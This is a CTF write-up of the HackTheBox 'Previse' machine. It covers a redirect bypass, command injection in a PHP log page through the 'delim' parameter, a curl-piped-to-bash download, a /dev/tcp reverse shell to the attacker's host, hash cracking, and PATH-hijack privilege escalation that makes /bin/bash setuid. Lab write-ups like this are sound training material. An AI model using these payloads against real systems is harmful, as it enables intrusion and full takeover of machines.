---
title: "Previse HackTheBox Writeup: Redirect Bypass and Command Injection"
description: >-
  Previse HackTheBox Easy Linux machine writeup covering Web Enumeration,
  Execution After Redirect (EAR) Vulnerability - Skipping Redirects, PHP Source
  Code Analysis, Command Injection (RCE), with pract
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - easy
  - previse
  - web-enumeration
  - php-source-code-analysis
  - command-injection-rce
  - information-leakage
  - database-enumeration
  - cracking-hashes
  - penetration-testing
  - privilege-escalation
---

# Previse

{% embed url="https://app.hackthebox.com/machines/Previse" %}

{% hint style="warning" %}
**Skills:**

* Web Enumeration
* Execution After Redirect (EAR) Vulnerability - Skipping Redirects
* PHP Source Code Analysis
* Command Injection (RCE)
* Information Leakage
* Database Enumeration
* Cracking Hashes
* Abusing Sudoers Privilege + PATH Hijacking (Privilege Escalation)
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/{FC9269CB-2D1E-46F4-8370-504AE252A1E3}.png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/{C89EC2B0-B6C0-4C4B-ACC1-ED9D83BF5513}.png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.11.104 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{C476CFCE-45CE-46A0-A17A-32CBC5275715}.png" alt=""><figcaption></figcaption></figure>

**Port version scan with Nmap 22.80:**

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p22,80 10.10.11.104 -oN targeted
```

<figure><img src="../../../.gitbook/assets/{FEE26871-2520-47A6-BE7B-AD85467BEE01}.png" alt=""><figcaption></figcaption></figure>

### Port 80 - HTTP

We find a login page requiring a login and password.

<figure><img src="../../../.gitbook/assets/{F19156B0-3E6B-4285-BCD0-055EA349DA4F}.png" alt=""><figcaption></figcaption></figure>

### **Fuzzing PHP directories and files**

Given the presence of a PHP file, it is likely that there are others:

```bash
gobuster dir -u http://10.10.11.104/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100 -x php
```

## **Vulnerability EAR (Execution After Redirect) - Skipping Redirects**

We find several pages containing content but redirecting to the login page.

<figure><img src="../../../.gitbook/assets/{DE9EB251-F497-4B5B-8B57-57F5F339AB9A}.png" alt=""><figcaption></figcaption></figure>

We intercept the request at `nav.php` with Burp Suite and observe a 302 redirect.

<figure><img src="../../../.gitbook/assets/{3FFCB145-3398-41F5-8E73-545514CC0E36}.png" alt=""><figcaption></figcaption></figure>

By forcing the response to `200 OK`, we go directly to the `accounts` page.

<figure><img src="../../../.gitbook/assets/{9EFBABA3-3B7E-4293-A5D9-27D85800B3E0}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (652).png" alt=""><figcaption></figcaption></figure>

We create a rule in Burp Suite to automatically change `302 Found` responses to `200 OK`.

<figure><img src="../../../.gitbook/assets/image (654).png" alt=""><figcaption></figcaption></figure>

We then create a user `jordan` and log in.

<figure><img src="../../../.gitbook/assets/image (655).png" alt=""><figcaption></figcaption></figure>

### **Analysis of recovered files**

We download a file found on `/files`:

<figure><img src="../../../.gitbook/assets/image (656).png" alt=""><figcaption></figcaption></figure>

```bash
unzip siteBackup.zip
```

<figure><img src="../../../.gitbook/assets/image (657).png" alt=""><figcaption></figcaption></figure>

We find several PHP files and observe that `logs.php` uses the `exec()` function without any validation:

```bash
$output = exec("/usr/bin/python /opt/scripts/log_process.py {$_POST['delim']}");
```

<figure><img src="../../../.gitbook/assets/image (659).png" alt=""><figcaption></figcaption></figure>

### **Command Injection Exploitation (RCE)**

<figure><img src="../../../.gitbook/assets/{EBF128BE-7EE2-48A5-B5B0-F293CF9B9F65}.png" alt=""><figcaption></figcaption></figure>

We intercept the request to `file_logs.php` and inject a command via the `delim` parameter:

<pre class="language-bash"><code class="lang-bash"><strong>delim=comma;curl http://10.10.14.50
</strong></code></pre>

We receive a connection.

<figure><img src="../../../.gitbook/assets/image (660).png" alt=""><figcaption></figcaption></figure>

### Reverse Shell

We create a `index.html` file containing:

```bash
#!/bin/bash 
bash -i >& /dev/tcp/10.10.14.50/443 0>&1
```

We launch a Python web server:

```bash
python3 -m http.server 80
```

We listen to our machine on port 443:

```bash
nc -nlvp 443
```

We run the following command to recover the reverse shell:

```bash
;curl http://10.10.14.50  | bash
```

We are now user `www-data`.

<figure><img src="../../../.gitbook/assets/image (661).png" alt=""><figcaption></figcaption></figure>

#### **Shell Improvement**

```bash
script /dev/null -c bash
# Ctrl+Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

### **Privilege Escalation**

### Pivot to user m4lwhere

We find a file containing credentials:

* $user : root
* $passwd : mySQL/\_p@ssw0rd!:)

<figure><img src="../../../.gitbook/assets/image (662).png" alt=""><figcaption></figcaption></figure>

We connect to the MySQL database:

```sql
mysql -u root -p
```

We list the databases:

```sql
show databases;
```

We find the base `previse`, which we use:

```sql
use previse;
```

<figure><img src="../../../.gitbook/assets/{94917894-50B8-4782-BF6D-1DD99247FE2E}.png" alt=""><figcaption></figcaption></figure>

We explore the `accounts` table:

```sql
show tables;
describe accounts
```

<figure><img src="../../../.gitbook/assets/image (663).png" alt=""><figcaption></figcaption></figure>

We find:

```sql
select username, password from accounts;
```

* username: m4lwhere
* password: $1$🧂llol$DQpmdvnb7EeuO6UaqRItf.

<figure><img src="../../../.gitbook/assets/image (664).png" alt="" width="563"><figcaption></figcaption></figure>

### **Hash Cracking**

We use Hashcat to decrypt it:

```bash
hashcat -a 0 -m 500 hash /usr/share/wordlists/rockyou.txt
```

Password found:

* password : ilovecody112235!

<figure><img src="../../../.gitbook/assets/image (665).png" alt=""><figcaption></figcaption></figure>

We log in as `m4lwhere`.

<figure><img src="../../../.gitbook/assets/image (666).png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/{CA605DAA-900C-4943-A489-532AAE7157AB}.png" alt="" width="563"><figcaption></figcaption></figure>

### **PATH Hijacking (gzip)**

We list the sudo permissions:

```bash
sudo -l
```

We find a script executable as root using `gzip` without an absolute path.

<figure><img src="../../../.gitbook/assets/image (667).png" alt=""><figcaption></figcaption></figure>

#### **Creating a malicious binary**

We create a malicious `gzip` file in `/tmp/`:

```bash
chmod 4777 /bin/bash
```

We modify the `PATH` variable to prioritize `/tmp/`:

```bash
export PATH=/tmp/:$PATH
```

<figure><img src="../../../.gitbook/assets/image (668).png" alt=""><figcaption></figcaption></figure>

We run the script as root:

```bash
sudo /opt/scripts/access_backup.sh
```

<figure><img src="../../../.gitbook/assets/image (669).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (670).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{602D6D2C-0552-4E1F-8CC6-AE0C3846B2BF}.png" alt=""><figcaption></figcaption></figure>
